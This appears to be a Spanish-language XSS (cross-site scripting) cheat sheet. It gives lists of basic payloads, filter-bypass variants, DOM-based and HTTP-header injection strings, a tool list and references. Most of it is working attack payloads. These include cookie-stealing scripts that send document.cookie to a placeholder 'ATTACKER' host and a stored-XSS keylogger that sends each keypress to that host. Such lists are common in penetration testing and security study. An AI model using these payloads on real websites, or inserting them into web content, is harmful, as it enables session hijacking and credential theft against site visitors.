# 🔥 XSS — Cross-Site Scripting

**Tags:** xss, injection, web, client-side

---

## Payloads Básicos

```
<script>alert(1)</script>
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
"><script>alert(1)</script>
'><script>alert(1)</script>
```

## Bypass de Filtros

```
<ScRiPt>alert(1)</ScRiPt>
<script>alert`1`</script>
<script>alert(String.fromCharCode(88,83,83))</script>
<img src="x" onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<svg><script>alert(1)<%2F script>
<iframe src="javascript:alert(1)">
```

## DOM-Based XSS

```
javascript:alert(document.cookie)
#"><img src=x onerror=alert(1)>
'-alert(1)-'
\';alert(1)//
```

## XSS para Robo de Cookies

```javascript
<script>document.location='http://ATTACKER/steal?c='+document.cookie</script>
<script>fetch('http://ATTACKER/?c='+btoa(document.cookie))</script>
<img src=x onerror="this.src='http://ATTACKER/?c='+document.cookie">
```

## XSS en Headers HTTP

```
Referer: <script>alert(1)</script>
User-Agent: <script>alert(1)</script>
X-Forwarded-For: <script>alert(1)</script>
```

## XSS Almacenado — Keylogger

```javascript
<script>
document.onkeypress = function(e) {
  fetch('http://ATTACKER/?k=' + btoa(e.key));
}
</script>
```

## Herramientas

- `dalfox` — Scanner XSS automatizado
- `XSStrike` — Bypass avanzado
- `XSSer` — Framework completo

## Referencias

- https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- https://owasp.org/www-community/attacks/xss/
